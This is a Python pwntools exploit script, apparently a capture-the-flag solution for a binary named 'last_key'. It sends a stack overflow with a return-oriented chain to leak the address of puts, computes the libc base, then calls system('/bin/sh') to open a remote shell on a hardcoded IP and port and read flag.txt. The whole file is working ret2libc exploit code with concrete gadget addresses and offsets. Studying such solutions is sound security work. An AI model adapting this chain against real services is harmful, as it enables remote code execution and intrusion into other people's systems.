from pwn import *

context.binary = ELF('/home/pyload/ctf/tokio/pwn/first/last_key', checksec=False)
elf = context.binary

ip = "94.237.57.211"
port = 36734
POP_RDI  = 0x40178d
RET      = 0x401790
PUTS_PLT = 0x401104
PUTS_GOT = 0x403f88
MAIN     = 0x401794
OFFSET   = 24   # 0x18

context.log_level = 'debug'
def solveToHallOfFame(io):
    buf = b''
    for _ in range(120):
        io.recvuntil(b'(L)eft: ', timeout=10)
        io.send(b'R')
        buf += io.recv(timeout=10) or b''
        if b'You won the game!!' in buf:
            break
    io.recvuntil(b'Fame:', timeout=2)

def leakPutsAddr(io):
    payload = b'A'*OFFSET
    payload += p64(POP_RDI)
    payload += p64(PUTS_GOT)
    payload += p64(PUTS_PLT)
    payload += p64(MAIN)
    io.sendline(b'Z'+payload)

    # collect lines for up to 2 seconds; pick the one that contains 0x7f (libc high byte)
    leak = None
    end = time.time() + 2.0
    while time.time() < end:
        try:
            line = io.recvline(timeout=0.1)
        except EOFError:
            break
        if not line:
            continue
        if b'\x7f' in line:
            # Take up to 6 bytes right before the 0x7f plus the 0x7f itself (little endian)
            i = line.rfind(b'\x7f')
            blob = line[max(0, i-6):i+1]          # e.g., b'\x0e\xc8\x70\x3b\x7f'
            leak = u64(blob.ljust(8, b'\x00'))
            log.info(f"RAW LEAK line: {line!r}")
            break

    if leak is None:
        log.failure("Did not find leak (likely read the wrong line or mis-synced).")
        return None

    log.success(f"puts@libc = 0x{leak:016x}")
    return leak
def createShell(io, system, binsh):
    solveToHallOfFame(io)
    payload = b'A'*OFFSET
    payload += p64(RET)
    payload += p64(POP_RDI)
    payload += p64(binsh)
    payload += p64(system)
    io.sendline(b'z'+payload)
    io.sendline(b'cat flag.txt || ls -la')
    io.interactive()

print(POP_RDI, PUTS_PLT, PUTS_GOT, MAIN, OFFSET)
p = elf.process()
p = remote(ip, port)

p.recvuntil(b'(L)eft: ', timeout=10)
solveToHallOfFame(p)
leaked = leakPutsAddr(p)
libc = ELF('./glibc/libc.so.6', checksec=False)
base = leaked - libc.symbols['puts']
libc.address = base
system = libc.symbols['system']
binsh  = next(libc.search(b"/bin/sh\x00"))
log.info(f"libc base = 0x{base:016x}")
log.info(f"system    = 0x{system:016x}")
log.info(f"/bin/sh   = 0x{binsh:016x}")

createShell(p, system, binsh)
# p.interactive()